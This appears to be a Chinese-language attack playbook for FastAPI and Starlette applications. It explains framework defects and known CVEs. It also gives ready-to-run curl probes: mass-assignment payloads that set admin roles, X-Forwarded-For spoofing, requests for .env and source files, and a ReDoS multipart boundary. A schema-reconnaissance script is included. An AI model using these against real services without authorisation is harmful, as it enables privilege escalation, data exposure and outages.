---
title: FastAPI 与 Starlette 攻击面
categories: ["web"]
topics: ["fastapi", "starlette", "openapi", "pydantic", "asgi"]
signals: ["openapi.json 可访问", "uvicorn 指纹", "detail Not Found", "422 校验错误体", "swagger-ui 静态资源"]
load_when: "目标响应头含 uvicorn/Starlette，或 /docs、/openapi.json、422 校验错误体出现；需要反推 Pydantic 模型、做类型混淆与依赖注入绕过时加载"
---

> **适用版本**：FastAPI 0.100–0.115.x、Starlette 0.27–0.47.x、Pydantic 1.10/2.x、uvicorn 0.23–0.35.x
> **最后更新**：2026-12-06
> **覆盖**：OpenAPI 泄露与 schema 推断、Pydantic 强制转换与批量赋值、Depends 依赖污染、静态文件挂载、multipart 解析缺陷、uvicorn 代理头信任
> **参考**：框架源码与 OSV 漏洞记录，见文末「参考来源」

**目录**

- 识别与 Triage
- 核心知识点
- 攻击链与解题流程
- 常见变体与绕过
- 工具与脚本模板
- 易错点与验证
- 进阶方向
- 参考来源

## 识别与 Triage

FastAPI 跑在 uvicorn（ASGI）上，指纹比 Flask/Django 更整：校验失败统一走 `{"detail": [...]}`，未匹配路由返回 `{"detail":"Not Found"}`，OpenAPI 默认挂三个端点。

第一信号清单：`server: uvicorn`；404 返回 JSON 而非 HTML 错误页；空 body 得到 `422 Unprocessable Entity` 且 `detail[].loc` 是字段路径；`/docs`、`/redoc`、`/openapi.json`、`/docs/swagger-ui-bundle.js` 任一命中；`openapi.json` 的 `info.title`/`info.version` 泄露服务名与版本。

可粘贴探测：

```bash
# 框架指纹
curl -s -i https://t.example.com/api/__nope__ | head -20
# OpenAPI 三端点及常见变体
for p in /openapi.json /docs /redoc /api/openapi.json /v1/openapi.json /openapi.yaml; do
  echo -n "$p "; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://t.example.com$p"; done
# 校验错误体：暴露字段名与类型
curl -s -X POST https://t.example.com/api/users -H 'Content-Type: application/json' -d '{}' | jq .
# 静态挂载与「看似穿越」
curl -s -o /dev/null -w '%{http_code}\n' https://t.example.com/static/index.html
```

「现象→推断」：

| 现象 | 推断 |
| --- | --- |
| `detail[].loc` 形如 `["body","price"]` | 校验错误来自请求体模型，字段名可直接枚举 |
| `detail[].loc` 含 `["body","items",0,"name"]` | 存在嵌套列表模型，可试超大数组/越界下标 |
| `/docs` 200 但 `/openapi.json` 403 | 反代按路径做 ACL，换 `/api/openapi.json`、`?format=json` 或 `Accept: application/json` |
| `securitySchemes` 为空 | 大概率无鉴权声明，鉴权写在业务代码里，越权面更大 |
| 字段有 `default` 却出现在 `required` 之外 | 该字段可用默认值绕过「必填」语义 |
| 响应字段比 schema 少 | 用了 `response_model_exclude_unset`，不代表内部无该字段 |
| `GET /metrics` 返回 Prometheus 文本 | instrumentator 默认 `/metrics` 无鉴权，泄露路由表与 QPS |

## 核心知识点

### OpenAPI 三端点与 schema 推断

`openapi_url="/openapi.json"`、`docs_url="/docs"`、`redoc_url="/redoc"` 均有默认值，只有显式设 `None` 才真关。`/openapi.json` 是机器可读的完整清单，价值高于 Swagger 页面：`paths` 给出全部路由与允许方法（含未在导航栏暴露的 `/internal/*`）；`components.schemas` 的模型名泄露分层（`UserCreate`、`AdminUpdate`）；`properties[].enum` 直接给出状态机取值；`format`/`maximum`/`minLength` 给出参数形态与边界；`required` + `default` 暴露服务端会补的默认值；每个操作的 `security: []` 是最直接的未授权线索。文末脚本一次性把这些打成清单。

### Pydantic 强制转换：真实行为与误传

Pydantic lax 模式（v1 默认、v2 默认）做的是宽松转换，不是随便转：

| 声明类型 | 传入 | 结果 |
| --- | --- | --- |
| `int` | `"1"`、`" 1 "`、`1.0` | `1` |
| `int` | `"1abc"`、`"0x10"` | 校验失败 |
| `bool` | `"false"`、`"0"`、`"off"`、`"no"` | `False` |
| `bool` | `"true"`、`"1"`、`"on"`、`"yes"`、`"t"`、`"y"` | `True` |
| `bool` | `2`、`"2"`、`"maybe"` | 校验失败 |

所以「`bool` 把 `"false"` 转成 `True`」不成立。真正让 `"false"` 变真值的是三种写法：`Union[str, bool]`（`"false"` 先匹配 `str`，业务 `if payload.is_admin:` 判真）、`Union[int, str]`（`"1"` 留在 `str` 分支，`== 1` 失败但 `in ["1"]` 成立）、自写 `@field_validator` 或 `bool(value)`（`bool("false") is True`）。

### `extra` 与模型到 ORM 的直通

`BaseModel` 默认 `extra="ignore"`。一旦写 `extra="allow"`，未声明字段会留在 `model_dump()` 里；若视图随后 `User.objects.create(**payload.model_dump())` 或 `User(**payload.dict())`，攻击者就能塞 `is_admin=true`、`role="admin"`、`balance=999999`。更隐蔽的是「只过滤了输出」：`response_model` 只决定响应怎么裁剪，对写入毫无约束；`response_model_exclude_unset=True` 让未提交字段不出现在响应里，于是越权写入在回显中看不见。

### Depends 与 dependency_overrides

`Depends(get_current_user)` 只是调用图，不产生强制。常见缺陷：`app.dependency_overrides[get_current_user] = lambda: User(id=1, is_admin=True)` 作为测试残留留在生产，全站鉴权失效且 `/docs` 看不出来；`OAuth2PasswordBearer(tokenUrl="token")` 只声明安全方案与文档入口，**不校验 token**；`APIKeyHeader(name="X-API-Key", auto_error=False)` 缺头时返回 `None`，依赖函数若写成 `if api_key and api_key != KEY` 就直接放行；依赖里 `HTTPException(status_code=500, detail=f"{e}")` 把数据库报错、文件路径、内部主机名回显。

### 静态文件挂载的真实边界

```python
# starlette/staticfiles.py:get_path / lookup_path
return os.path.normpath(os.path.join(*route_path.split("/")))        # 先消掉 ..
if path.startswith(("/", "\\")): return "", None
real = os.path.abspath(p) if self.follow_symlink else os.path.realpath(p)
if os.path.commonpath([real, directory]) != str(directory): continue
```

`normpath` 消掉 `..`、`commonpath` 再兜一层，**现行版本的纯 `../` 穿越基本打不通**。真实可利用面是配置与部署错配：`directory="."` 或 `"/"` 让根目录变成可读范围（`/static/app/main.py`、`/static/.env` 直接下载）；`follow_symlink=True` 时用 `abspath` 而非 `realpath`，软链接目标不再被 `commonpath` 拦；`html=True` 命中目录拼 `index.html`、路径不以 `/` 结尾则 302 补斜杠、全未命中时尝试 `404.html` 并以 **404 状态码**返回其内容（目录枚举与源码片段泄露都从这里来）；反代 `X-Forwarded-Prefix`/`root_path` 与 `scope["path"]` 混用会让挂载点前移到根。

### multipart 与上传链的三条真实 CVE

| 编号 | 组件与区间 | 机制 |
| --- | --- | --- |
| CVE-2024-24762 | python-multipart < 0.0.7；Starlette < 0.36.2；FastAPI < 0.109.1 | 正则解析 `Content-Type` 的 options，特制 `boundary=` 触发灾难性回溯，单请求占满事件循环分钟级 |
| CVE-2024-47874 | Starlette < 0.40.0 | 不带 `filename` 的 part 当文本字段处理，缓冲无上限，分片累积绕过反代 body 限制，直接 OOM |
| CVE-2025-54121 | Starlette < 0.47.2 | `UploadFile.write` 只判 `self._in_memory`，未预判本次写入触发 `SpooledTemporaryFile` rollover，在主线程做磁盘 IO，阻塞事件循环 |

三条都不是 RCE，但都是单请求打瘫级别：CVE-2024-47874 的 CVSS v4 为 8.7，且 `client_max_body_size` 拦不住分片累积。

### uvicorn 的代理头默认值

`uvicorn/config.py` 中 `proxy_headers: bool = True`——默认就开；`forwarded_allow_ips` 取环境变量 `FORWARDED_ALLOW_IPS`，兜底 `"127.0.0.1,::1"`。于是：反代与 uvicorn 同机时，反代透传的 `X-Forwarded-For` 被信任，`request.client.host` 变成客户端可控值；反代若写 `proxy_set_header X-Forwarded-For $http_x_forwarded_for;`，整条客户端值原样采信；为「容器里能跑」改成 `--forwarded-allow-ips="*"` 后任何直连都能伪造 IP，限流、审计、IP 白名单全失效。`root_path=""` 默认，与反代剥掉的前缀不一致时 `request.url_for` 与重定向会指向错误主机。

### 事件循环阻塞与后台任务

`async def` 路由里调同步 IO（`requests`、`time.sleep`、同步 DB 驱动）会卡住整个 worker 的事件循环；`BackgroundTasks` 在响应后执行，端点无鉴权无频控即资源放大器。

## 攻击链与解题流程

### Step 1：确认框架与版本

目的：把「像 FastAPI」变成「是 FastAPI，且知道版本区间」，决定走 schema 推断还是直接打解析层 CVE。

```bash
curl -s -i https://t.example.com/ | sed -n '1,15p'
curl -s https://t.example.com/api/nope | head -c 200; echo
curl -s https://t.example.com/openapi.json | jq -r '.info.title, .info.version, (.paths|length)'
```

失败分支：

- 404 返回 HTML：不是 FastAPI，转 Django/Flask 卡片。
- `/openapi.json` 403/404：试 `/api/v1/openapi.json`、`/openapi.yaml`、`?format=json`。
- 全部关闭：靠 422 结构与 `server: uvicorn` 继续盲测（从 Step 3 起）。

### Step 2：拉 schema 反推接口与模型

目的：拿到完整路由表、字段名、枚举、必填项与鉴权声明，形成可测清单。

```bash
curl -s https://t.example.com/openapi.json -o spec.json
jq -r '.paths|to_entries[]|.key as $p|.value|to_entries[]|"\(.key|ascii_upcase) \($p) \(.value.security // "NOAUTH")"' spec.json
jq -r '.components.schemas|to_entries[]|.key as $n|.value.properties|to_entries[]|"\($n).\(.key) \(.value.type // .value["$ref"] // "?") \(.value.enum // "")"' spec.json
```

失败分支：

- `components.schemas` 为空：项目用 `response_model=None` 或纯 dict 返回，只能靠 422 逐字段猜。
- paths 极少：存在多个 FastAPI 实例（`Mount` 子应用），试 `/api/openapi.json`、`/internal/openapi.json`。
- 只有 `$ref` 未展开：翻 `components.schemas`，路径名可能泄露仓库结构。

### Step 3：类型混淆与批量赋值

目的：用「看着是数字/布尔」的字段做类型绕过，用 `extra=allow` 或被输出过滤掩盖的字段做提权写入。

```bash
curl -s -X POST https://t.example.com/api/orders -H 'Content-Type: application/json' -d '{"price":"1","quantity":"1"}'
curl -s -X POST https://t.example.com/api/users/me -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer <low-priv>' -d '{"is_admin":"yes"}'
curl -s -X PATCH https://t.example.com/api/users/me -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer <low-priv>' -d '{"email":"a@b.c","role":"admin","balance":999999,"is_staff":true}'
```

失败分支：

- 全 422 且 `detail[].type` 为 `int_parsing`：strict 模式关掉了 lax 转换，转 Step 4。
- 200 但字段未落库：输出模型过滤 + 业务白名单，换 `PUT`/`PATCH` 或 `/admin` 专用接口。
- 403/404 而非 422：字段名不在模型里，回 Step 2。

### Step 4：依赖与鉴权缺陷

目的：验证鉴权是否真挂到路由上，以及是否存在测试残留的全局放行。

```bash
for p in /api/users /api/admin/users /api/me /api/internal/config; do
  printf '%s -> ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "https://t.example.com$p"; done
curl -s -o /dev/null -w 'no-header:%{http_code}\n' https://t.example.com/api/secure
curl -s -o /dev/null -w 'bad-key:%{http_code}\n' -H 'X-API-Key: bad' https://t.example.com/api/secure
curl -s https://t.example.com/api/whoami -H 'X-Forwarded-For: 127.0.0.1'
```

失败分支：

- 全 401/403 且 body 一致：鉴权正常，转 Step 5。
- 缺头 200、错头 401：确认 `auto_error=False` 且判断写错，直接取数据。
- `/api/whoami` 回显 `127.0.0.1`：`--proxy-headers` 生效且信任 127.0.0.1 转发，可伪造内网来源绕 IP 白名单。

### Step 5：静态挂载与部署层

目的：从应用层缝隙转到配置错配——静态目录、代理头、后台任务、监控端点。

```bash
for f in /static/app/main.py /static/.env /static/%2e%2e/app/main.py; do
  printf '%s -> ' "$f"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://t.example.com$f"; done
for f in /metrics /health /healthz /__debug__; do
  printf '%s -> ' "$f"; curl -s -o /dev/null -w '%{http_code}\n' "https://t.example.com$f"; done
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' -X POST https://t.example.com/api/upload \
  -H 'Content-Type: multipart/form-data; boundary=--(a+)+$' --data-binary 'x'
```

失败分支：

- 静态路径全 404：未挂载或挂在非默认前缀，回 Step 2 找 `Mount` 声明路径。
- `/metrics` 404：试 `/api/metrics`。
- multipart 探测被反代 400：`Content-Type` 被规范化，直连源站端口或改分片 body。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `Union[str, bool]` 真值绕过 | 联合类型且字符串排前 | `"false"` 落 `str` 分支，`if field:` 判真，权限开关被打开 |
| `Optional` 缺省绕过必填 | 字段 `Optional[X] = None` 且业务 `if not x: 用默认值` | 省略字段比伪造字段更易通过，默认值常不止 `role="user"` |
| `extra="allow"` 批量赋值 | 模型开 allow + `**model_dump()` | 塞 `is_admin`/`role`/`balance`，写入路径无白名单 |
| `response_model` 假防护 | 只有输出模型做裁剪 | 越权字段已写库但回显看不到，需列表/统计接口侧证 |
| `APIKeyHeader(auto_error=False)` | 依赖未判 `None` | 缺头 200、错头 401 的组合就是铁证 |
| `dependency_overrides` 残留 | 生产代码含测试覆盖 | `/docs` 看不出，只能靠「无凭证拿数据」验证 |
| `StaticFiles(html=True)` | 目录挂载 + 未命中走 `404.html` | 302 补斜杠泄露目录存在性，404 页常带源码片段 |
| `--proxy-headers` + 同机反代 | uvicorn 默认 `proxy_headers=True` | 反代用 `$http_x_forwarded_for` 透传时客户端 IP 完全可控 |
| `/metrics` 默认暴露 | 装了 instrumentator 未保护 | 路由表、QPS、异常计数，补全 Step 2 盲区 |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| Python | 3.9+ | 跑 openapi_intel 脚本 | 纯标准库，不触发装包告警 |
| curl | 7.68+ | 单点探测 | `-w '%{http_code}'` 批量扫路径 |
| jq | 1.6+ | 解析 `openapi.json` | 无 jq 用脚本内 `json` 模块 |
| requests | 2.31+ | 并发批测与类型混淆 | 需实测目标是否对 UA 敏感 |

脚本：抓 `openapi.json` 并输出端点/字段/枚举/鉴权清单（纯标准库，可直接跑）。

```python
#!/usr/bin/env python3
"""openapi_intel.py — 从 /openapi.json 生成可测清单。用法: python openapi_intel.py https://t.example.com"""
import json, sys, urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://t.example.com"
PATHS = ["/openapi.json", "/api/openapi.json", "/v1/openapi.json"]

def deref(spec, node, depth=0):
    while isinstance(node, dict) and "$ref" in node and depth < 5:
        cur = spec
        for part in node["$ref"].lstrip("#/").split("/"):
            cur = cur.get(part, {})
        node, depth = cur, depth + 1
    return node if isinstance(node, dict) else {}

spec = None
for p in PATHS:
    try:
        with urllib.request.urlopen(BASE + p, timeout=10) as r:
            spec = json.loads(r.read().decode("utf-8", "replace"))
        print(f"[+] {p} {r.status}"); break
    except Exception as e:
        print(f"[-] {p} {e}")
if not spec:
    sys.exit("no openapi document")

print(f"== {spec.get('info', {}).get('title')} {spec.get('info', {}).get('version')}")
for path, ops in spec.get("paths", {}).items():
    for method, op in ops.items():
        if method not in ("get", "post", "put", "patch", "delete"):
            continue
        sec = op.get("security", spec.get("security"))
        print(f"{method.upper():6} {path}{'  NOAUTH' if not sec else ''}")
        schema = deref(spec, op.get("requestBody", {}).get("content", {})
                       .get("application/json", {}).get("schema", {}))
        req = set(schema.get("required", []))
        for name, sch in schema.get("properties", {}).items():
            sch = deref(spec, sch)
            tail = f" enum={sch['enum']}" if "enum" in sch else ""
            tail += f" default={sch['default']!r}" if "default" in sch else ""
            print(f"   - {name}: {sch.get('type', '?')}{' (required)' if name in req else ''}{tail}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 `response_model` 能防越权写入 | 回显没有 `role` 就认定没写进去 | PATCH 后 GET 全字段、查列表/统计接口、二次登录看权限 |
| 以为 `../` 能穿 `StaticFiles` | 构造 `/static/../app/main.py` 一直 404，怀疑编码 | 读该版本 `staticfiles.py` 确认 `normpath`+`commonpath`；改测目录误配与软链接 |
| 以为关了 `/docs` 就没 schema | `/docs` 404 后放弃 | 单独试 `/openapi.json`、`/redoc`；`openapi_url=None` 才是真关 |
| 把 `bool("false")` 当 Pydantic 行为 | 用 `{"is_admin":"false"}` 期望提权，实测无效 | 先测 `{"is_admin":"yes"}`；`"false"` 仅在 `Union[str,bool]` 分支有效 |
| 用错版本的 CVE 区间 | 对 Starlette 0.45 打 CVE-2024-47874 打不动 | 先指纹版本（`info.version`、错误页、`Server` 头）再对区间 |
| `--proxy-headers` 已关仍判 XFF | 伪造 `X-Forwarded-For` 无效果 | 看 `/api/whoami` 是否回显；`request.client` 与 `request.headers` 分开断言 |
| 把上传当 RCE 打 | 传 webshell 一直 413/422 | FastAPI 上传默认落 `SpooledTemporaryFile`，先确认写盘落地点 |
| 把 422 当业务拒绝 | 见 422 就换 payload，漏掉「校验层已接受」 | 看 `detail[].type`：`*_parsing` 是校验层，`value_error` 是自定义校验 |

## 进阶方向

- **多实例与 Mount 拓扑**：主应用与子应用各带 `openapi_url`，逐个枚举才拼得全路由图，子应用常承载 `/internal`。
- **Pydantic v1 → v2 差异面**：`Union` 求值顺序、`strict` 配置、`exclude_unset` 语义变化会改变可批量赋值的字段。
- **ASGI 中间件顺序**：`TrustedHostMiddleware`、`CORSMiddleware`、自定义鉴权中间件的注册顺序决定谁先拒绝，倒序即绕过。
- **依赖注入图审计**：把 `dependency_overrides`、`router.dependencies`、`Security()` 画成图，找「只在子路由声明、父路由未声明」的空洞。

## 参考来源

- FastAPI 官方文档（路径操作、依赖、安全方案）—— https://fastapi.tiangolo.com/ （访问于 2026-12-06）
- Starlette 官方文档（StaticFiles、Middleware、Requests）—— https://www.starlette.io/ （访问于 2026-12-06）
- Starlette `staticfiles.py`（`get_path`/`lookup_path`/`commonpath` 实现）—— https://github.com/encode/starlette/blob/master/starlette/staticfiles.py （访问于 2026-12-06）
- uvicorn `config.py`（`proxy_headers`、`forwarded_allow_ips`、`root_path` 默认值）—— https://github.com/encode/uvicorn/blob/master/uvicorn/config.py （访问于 2026-12-06）
- CVE-2024-24762（python-multipart `Content-Type` 正则 ReDoS，修复 0.0.7 / Starlette 0.36.2 / FastAPI 0.109.1）—— https://osv.dev/vulnerability/CVE-2024-24762 （访问于 2026-12-06）
- CVE-2024-47874（Starlette < 0.40.0 multipart 无大小上限缓冲）—— https://github.com/advisories/GHSA-f96h-pmfr-66vw （访问于 2026-12-06）
- CVE-2025-54121（Starlette < 0.47.2 `UploadFile.write` rollover 阻塞事件循环）—— https://github.com/advisories/GHSA-2c2j-9gv5-cj73 （访问于 2026-12-06）
- Pydantic 类型转换表（lax/strict 下 `int`/`bool`/`str` 接受范围）—— https://docs.pydantic.dev/latest/conversion/table/ （访问于 2026-12-06）
